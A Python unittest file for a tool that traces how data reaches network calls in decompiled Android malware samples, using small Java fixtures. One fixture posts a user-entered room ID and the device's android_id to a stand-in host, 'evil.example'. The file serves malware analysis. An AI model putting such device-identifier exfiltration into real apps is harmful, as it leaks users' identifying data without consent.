import tempfile
import unittest
from pathlib import Path

from trace_analysis.ch5_backward import message_chain_rows, recovery_depth_row


class Ch5SinkDrivenTests(unittest.TestCase):
    def _root(self, files):
        td=tempfile.TemporaryDirectory()
        root=Path(td.name)
        for rel,text in files.items():
            p=root/rel;p.parent.mkdir(parents=True,exist_ok=True);p.write_text(text,encoding='utf-8')
        return td,root

    def test_okhttp_json_body_complete_chain(self):
        td,root=self._root({'sources/app/A.java':r'''
            package app;
            import okhttp3.*; import org.json.JSONObject;
            class A {
              void send(android.widget.EditText e) throws Exception {
                JSONObject j = new JSONObject();
                j.put("roomId", e.getText().toString());
                j.put("deviceId", android.provider.Settings.Secure.getString(null,"android_id"));
                new OkHttpClient().newCall(new Request.Builder().url("https://evil.example/api/room/join")
                  .post(RequestBody.create(MediaType.parse("application/json"), j.toString())).build()).execute();
              }
            }
        '''})
        try:
            rows=message_chain_rows('s','malicious','meeting',root,'Custom RTC')
            hits=[r for r in rows if r['transport']=='HTTP' and 'roomId' in r['schema_fields']]
            self.assertTrue(hits)
            self.assertEqual(hits[0]['recovery_depth'],'L5')
            self.assertEqual(hits[0]['evidence_level'],'complete_chain')
            self.assertIn('JSONObject.toString',hits[0]['serializer'])
            self.assertIn('/api/room/join',hits[0]['endpoint_if_available'])
        finally:td.cleanup()

    def test_json_without_sink_is_not_chain(self):
        td,root=self._root({'sources/app/A.java':r'''
            package app; import org.json.JSONObject;
            class A { void f(String x) throws Exception { JSONObject j=new JSONObject();j.put("roomId",x);String s=j.toString(); } }
        '''})
        try:
            rows=message_chain_rows('s','malicious','meeting',root,'Custom')
            self.assertEqual(rows,[])
        finally:td.cleanup()

    def test_websocket_wrapper_and_gson(self):
        td,root=self._root({
          'sources/app/WS.java':r'''
            package app; import okhttp3.WebSocket;
            class WS {
 WebSocket webSocket;
 boolean sendMessage(String s){
   return webSocket.send(s);
 }
}
          ''',
          'sources/app/M.java':r'''
            package app; import com.google.gson.Gson;
            class M {
 WS ws;
 void f(String room,String text){
   ws.sendMessage(new Gson().toJson(new Msg(room,text)));
 }
}
          ''',
          'sources/app/Msg.java':r'''
            package app;
class Msg {
 String room; String text;
 Msg(String a,String b){
   this.room=a; this.text=b;
 }
}
          '''})
        try:
            rows=message_chain_rows('s','malicious','nfc',root,'NFU/NfcShare core')
            hits=[r for r in rows if r['transport']=='WebSocket' and 'Gson' in r['serializer']]
            self.assertTrue(hits)
            self.assertIn('room',hits[0]['schema_fields'])
            self.assertEqual(hits[0]['evidence_level'],'complete_chain')
        finally:td.cleanup()

    def test_handler_send_not_websocket(self):
        td,root=self._root({'sources/app/A.java':r'''
            package app; class A { android.os.Handler handler; void f(android.os.Message m){ handler.sendMessage(m); } }
        '''})
        try:
            rows=message_chain_rows('s','malicious','meeting',root,'Custom')
            self.assertEqual(rows,[])
        finally:td.cleanup()

    def test_recovery_depth_is_monotonic(self):
        rows=[{'recovery_depth':'L4','evidence_level':'bound_flow','stop_boundary':'exact_fields_not_recovered'}]
        d=recovery_depth_row('s','x','meeting','Custom',rows)
        self.assertEqual([d[f'L{i}'] for i in range(6)],[1,1,1,1,1,0])
        self.assertEqual(d['max_recovery_depth'],'L4')


if __name__=='__main__':
    unittest.main()

class Ch5SinkDrivenWrapperMergeTests(unittest.TestCase):
    def _root(self, files):
        td=tempfile.TemporaryDirectory(); root=Path(td.name)
        for rel,text in files.items():
            p=root/rel; p.parent.mkdir(parents=True,exist_ok=True); p.write_text(text,encoding='utf-8')
        return td,root

    def test_retrofit_typed_interface_body_and_fields(self):
        td,root=self._root({
          'sources/app/Api.java':r'''
            package app; import retrofit2.Call; import retrofit2.http.*;
            interface Api { @POST("/api/room/join") Call<String> join(@Body Req body, @Header("token") String token); }
          ''',
          'sources/app/Req.java':r'''
            package app; class Req { String roomId; String uid; Req(String a,String b){this.roomId=a;this.uid=b;} }
          ''',
          'sources/app/C.java':r'''
            package app; import retrofit2.*; import retrofit2.converter.gson.GsonConverterFactory;
            class C { Retrofit r=new Retrofit.Builder().baseUrl("https://x.example/").addConverterFactory(GsonConverterFactory.create()).build(); Api api=r.create(Api.class);
              void f(android.widget.EditText e,String tok){ api.join(new Req(e.getText().toString(),"7"),tok); }
            }
          '''})
        try:
            rows=message_chain_rows('s','malicious','meeting',root,'Custom')
            hit=[r for r in rows if r['network_sink']=='Retrofit Api.join']
            self.assertTrue(hit)
            self.assertIn('roomId',hit[0]['schema_fields'])
            self.assertIn('token',hit[0]['schema_fields'])
            self.assertEqual(hit[0]['transport'],'HTTP')
            self.assertIn('/api/room/join',hit[0]['endpoint_if_available'])
            self.assertEqual(hit[0]['evidence_level'],'complete_chain')
        finally: td.cleanup()

    def test_unique_dispatch_wrapper_bridge(self):
        td,root=self._root({
          'resources/AndroidManifest.xml':r'''<manifest package="app"><application/></manifest>''',
          'sources/app/W.java':r'''
            package app; import okhttp3.WebSocket;
            class W {
              WebSocket ws;
              void sendOuter(String x){ sendInner(x); }
              void sendInner(String y){ ws.send(y); }
            }
          ''',
          'sources/app/A.java':r'''
            package app;
            class A {
              W w;
              void f(String x){ String v=x+"!"; w.sendOuter(v); }
            }
          '''})
        try:
            rows=message_chain_rows('s','malicious','meeting',root,'Custom')
            self.assertTrue(any(r['evidence_level'] in {'bound_flow','complete_chain'} and int(r['interprocedural_hops'])>=1 for r in rows))
        finally: td.cleanup()

    def test_generic_send_without_typed_network_receiver_stays_negative(self):
        td,root=self._root({'sources/app/A.java':r'''package app; class Bus { void send(String x){} } class A { Bus bus; void f(String x){ bus.send(x); } }'''})
        try:
            self.assertEqual(message_chain_rows('s','malicious','meeting',root,'Custom'),[])
        finally: td.cleanup()

class Ch5SinkDrivenDeepRecoveryTests(unittest.TestCase):
    def _root(self, files):
        td=tempfile.TemporaryDirectory(); root=Path(td.name)
        for rel,text in files.items():
            p=root/rel;p.parent.mkdir(parents=True,exist_ok=True);p.write_text(text,encoding='utf-8')
        return td,root

    def test_trtc_json_bytes_alias_chain_complete(self):
        td,root=self._root({'sources/app/T.java':r'''
          package app; import org.json.JSONObject; import com.tencent.trtc.TRTCCloud;
          class T { TRTCCloud cloud;
            void f(int msg) throws Exception {
              JSONObject j=new JSONObject(); j.put("type",msg);
              String s=j.toString(); byte[] b=s.getBytes("UTF-8");
              cloud.sendCustomCmdMsg(1,b,true,true);
            }
          }
        '''})
        try:
            rows=message_chain_rows('s','malicious','meeting',root,'TRTC/TXLiteAV')
            hit=[r for r in rows if r['network_sink']=='sendCustomCmdMsg']
            self.assertTrue(hit)
            self.assertEqual(hit[0]['evidence_level'],'complete_chain')
            self.assertEqual(hit[0]['recovery_depth'],'L4')
            self.assertIn('source_not_recovered',hit[0]['stop_boundary'])
            self.assertIn('type',hit[0]['schema_fields'])
            self.assertIn('JSONObject.toString',hit[0]['serializer'])
            self.assertIn('getBytes',hit[0]['encoding'])
        finally: td.cleanup()

    def test_trtc_params_unknown_origins_are_l4_bound_not_fake_complete(self):
        td,root=self._root({'sources/app/T.java':r'''
          package app; import com.tencent.trtc.TRTCCloud;
          class TRTCParams { int sdkAppId; String userId; String userSig; String strRoomId; int role; }
          class T { TRTCCloud cloud;
            void f(String token,String room,String uid) {
              org.json.JSONObject unrelated=new org.json.JSONObject(); String x=unrelated.toString();
              TRTCParams p=new TRTCParams(); p.sdkAppId=123; p.userId=uid; p.userSig=token; p.strRoomId="r-"+room; p.role=20;
              cloud.enterRoom(p,1);
            }
          }
        '''})
        try:
            rows=message_chain_rows('s','malicious','meeting',root,'TRTC/TXLiteAV')
            hit=[r for r in rows if r['network_sink']=='enterRoom']
            self.assertTrue(hit)
            self.assertEqual(hit[0]['recovery_depth'],'L4')
            self.assertIn('source_not_recovered',hit[0]['stop_boundary'])
            self.assertEqual(hit[0]['evidence_level'],'bound_flow')
            self.assertEqual(hit[0]['serializer'],'')
            self.assertIn('userSig',hit[0]['schema_fields'])
            self.assertIn('strRoomId',hit[0]['schema_fields'])
            self.assertIn('sdk_internal_transform_not_visible',hit[0]['stop_boundary'])
        finally: td.cleanup()

    def test_application_serializer_method_to_rts_json(self):
        td,root=self._root({
          'sources/app/ChatMessage.java':r'''
            package app; import org.json.JSONObject;
            class ChatMessage { String sender; String content; long timestamp;
              ChatMessage(String s,String c,long t){this.sender=s;this.content=c;this.timestamp=t;}
              String toRtsJson() throws Exception { JSONObject j=new JSONObject(); j.put("nickname",this.sender); j.put("text",this.content); j.put("timestamp",this.timestamp); return j.toString(); }
            }
          ''',
          'sources/app/A.java':r'''
            package app; import com.ss.bytertc.engine.RTCRoom;
            class A { RTCRoom room; void f(String user,String text){ ChatMessage m=new ChatMessage(user,text,System.currentTimeMillis()); String wire=m.toRtsJson(); room.sendRoomMessage(wire); } }
          '''})
        try:
            rows=message_chain_rows('s','malicious','meeting',root,'ByteRTC/Volcengine RTC')
            hit=[r for r in rows if r['network_sink']=='sendRoomMessage']
            self.assertTrue(hit)
            self.assertEqual(hit[0]['evidence_level'],'complete_chain')
            self.assertIn('nickname',hit[0]['schema_fields'])
            self.assertIn('text',hit[0]['schema_fields'])
            self.assertIn('timestamp',hit[0]['schema_fields'])
        finally: td.cleanup()

class Ch5AgoraOverloadTests(unittest.TestCase):
    def _root(self, files):
        td=tempfile.TemporaryDirectory(); root=Path(td.name)
        for rel,text in files.items():
            p=root/rel;p.parent.mkdir(parents=True,exist_ok=True);p.write_text(text,encoding='utf-8')
        return td,root

    def test_agora_modern_join_channel_uid_is_third_argument(self):
        td,root=self._root({'sources/app/A.java':r'''
          package app; import io.agora.rtc2.RtcEngine; import io.agora.rtc2.ChannelMediaOptions;
          class A { RtcEngine rtcEngine;
            void f(String token,String channel,int uid) {
              ChannelMediaOptions options=new ChannelMediaOptions();
              rtcEngine.joinChannel(token,channel,uid,options);
            }
          }
        '''})
        try:
            rows=message_chain_rows('s','malicious','meeting',root,'Agora')
            hit=[r for r in rows if r['network_sink']=='joinChannel']
            self.assertTrue(hit)
            self.assertIn('uid=',hit[0]['payload_source'])
            self.assertNotIn('uid=options',hit[0]['payload_source'])
            self.assertIn('uid',hit[0]['schema_fields'])
        finally: td.cleanup()

    def test_agora_legacy_join_channel_uid_is_fourth_argument(self):
        td,root=self._root({'sources/app/A.java':r'''
          package app; import io.agora.rtc.RtcEngine;
          class A { RtcEngine rtcEngine;
            void f(String token,String channel,String optionalInfo,int uid) {
              rtcEngine.joinChannel(token,channel,optionalInfo,uid);
            }
          }
        '''})
        try:
            rows=message_chain_rows('s','malicious','meeting',root,'Agora')
            hit=[r for r in rows if r['network_sink']=='joinChannel']
            self.assertTrue(hit)
            self.assertIn('uid=',hit[0]['payload_source'])
            self.assertNotIn('uid=optionalInfo',hit[0]['payload_source'])
            self.assertIn('uid',hit[0]['schema_fields'])
        finally: td.cleanup()

class Ch5SessionSetupTests(unittest.TestCase):
    def _root(self, files):
        td=tempfile.TemporaryDirectory(); root=Path(td.name)
        for rel,text in files.items():
            p=root/rel;p.parent.mkdir(parents=True,exist_ok=True);p.write_text(text,encoding='utf-8')
        return td,root

    def test_okhttp_websocket_connection_setup(self):
        td,root=self._root({'sources/app/A.java':r'''
          package app; import okhttp3.*;
          class A { OkHttpClient client; WebSocketListener listener;
            void f(){ Request r=new Request.Builder().url("wss://relay.example/ws/chat").build(); client.newWebSocket(r,listener); }
          }
        '''})
        try:
            rows=message_chain_rows('s','malicious','meeting',root,'Custom')
            hit=[r for r in rows if r['network_sink']=='OkHttpClient.newWebSocket']
            self.assertTrue(hit)
            self.assertEqual(hit[0]['transport'],'WebSocket')
            self.assertIn('relay.example',hit[0]['endpoint_if_available'])
            self.assertEqual(hit[0]['recovery_depth'],'L2')
        finally: td.cleanup()

    def test_direct_socket_host_port_setup(self):
        td,root=self._root({'sources/app/A.java':r'''
          package app; import java.net.Socket;
          class A { void f() throws Exception { Socket s=new Socket("relay.example",8801); } }
        '''})
        try:
            rows=message_chain_rows('s','malicious','meeting',root,'Custom')
            hit=[r for r in rows if r['network_sink']=='java.net.Socket.<init>']
            self.assertTrue(hit)
            self.assertEqual(hit[0]['endpoint_if_available'],'relay.example:8801')
            self.assertIn('server',hit[0]['schema_fields'])
        finally: td.cleanup()

    def test_mmkv_getter_is_persisted_only_when_body_proves_it(self):
        td,root=self._root({
          'sources/app/UserShareConfig.java':r'''package app; class UserShareConfig { static UserShareConfig INSTANCE; MMKV mmkv; int getUid(){ return mmkv.decodeInt("uid",0); } }''',
          'sources/app/T.java':r'''package app; import com.tencent.trtc.TRTCCloud; class TRTCParams { String userId; } class T { TRTCCloud c; void f(){ TRTCParams p=new TRTCParams(); p.userId=String.valueOf(UserShareConfig.INSTANCE.getUid()); c.enterRoom(p,1); } }'''
        })
        try:
            rows=message_chain_rows('s','malicious','meeting',root,'TRTC/TXLiteAV')
            hit=[r for r in rows if r['network_sink']=='enterRoom']
            self.assertTrue(hit)
            self.assertEqual(hit[0]['source_type'],'local_persisted')
        finally: td.cleanup()

class Ch5SemanticDedupTests(unittest.TestCase):
    def test_semantic_dedup_never_upgrades_evidence(self):
        from trace_analysis.ch5_backward import semantic_dedup_rows
        base={'sample_id':'s','set_name':'m','category':'meeting','technical_route':'X','transport':'HTTP','session_semantics':'request:/x','payload_semantics':'user','payload_source':'uid=a','source_type':'unknown','schema_fields':'uid','serializer':'Gson','encoding':'','compression':'','crypto':'','transform_chain':'Gson -> HTTP POST','network_sink':'OkHttp','endpoint_if_available':'https://x/x','evidence_level':'complete_chain','interprocedural_hops':0,'stop_boundary':'','artifact_provenance':'decompiled_source','relative_path':'A.java','line':1,'recovery_depth':'L5','evidence':'x'}
        b=dict(base);b.update(relative_path='B.java',line=2,payload_source='uid=b')
        d=semantic_dedup_rows([base,b])
        self.assertEqual(len(d),1)
        self.assertEqual(d[0]['occurrence_count'],2)
        self.assertEqual(d[0]['evidence_level'],'complete_chain')

class Ch5NfcGatePrecisionTests(unittest.TestCase):
    def test_unrelated_tostring_does_not_become_json_serializer(self):
        td=tempfile.TemporaryDirectory(); root=Path(td.name); p=root/'sources/app/N.java';p.parent.mkdir(parents=True)
        p.write_text(r'''package app;
          class ServerConnection { void send(String s, byte[] b){} }
          class Msg { static B newBuilder(){return new B();} static class B { B setOpcode(int x){return this;} B setData(byte[] x){return this;} Msg build(){return new Msg();} } byte[] toByteArray(){return new byte[0];} }
          class N { ServerConnection mConnection; void f(String session,byte[] data){ Object x=new Object(); String dbg=x.toString(); mConnection.send(session, Msg.newBuilder().setOpcode(1).setData(data).build().toByteArray()); } }
        ''',encoding='utf-8')
        try:
            rows=message_chain_rows('s','malicious','nfc',root,'NFCGate core')
            self.assertTrue(all('JSONObject' not in r['serializer'] for r in rows))
            self.assertFalse(any(r['evidence_level']=='complete_chain' for r in rows))
            self.assertFalse(any(r['transport'].startswith('Socket') for r in rows))
        finally: td.cleanup()
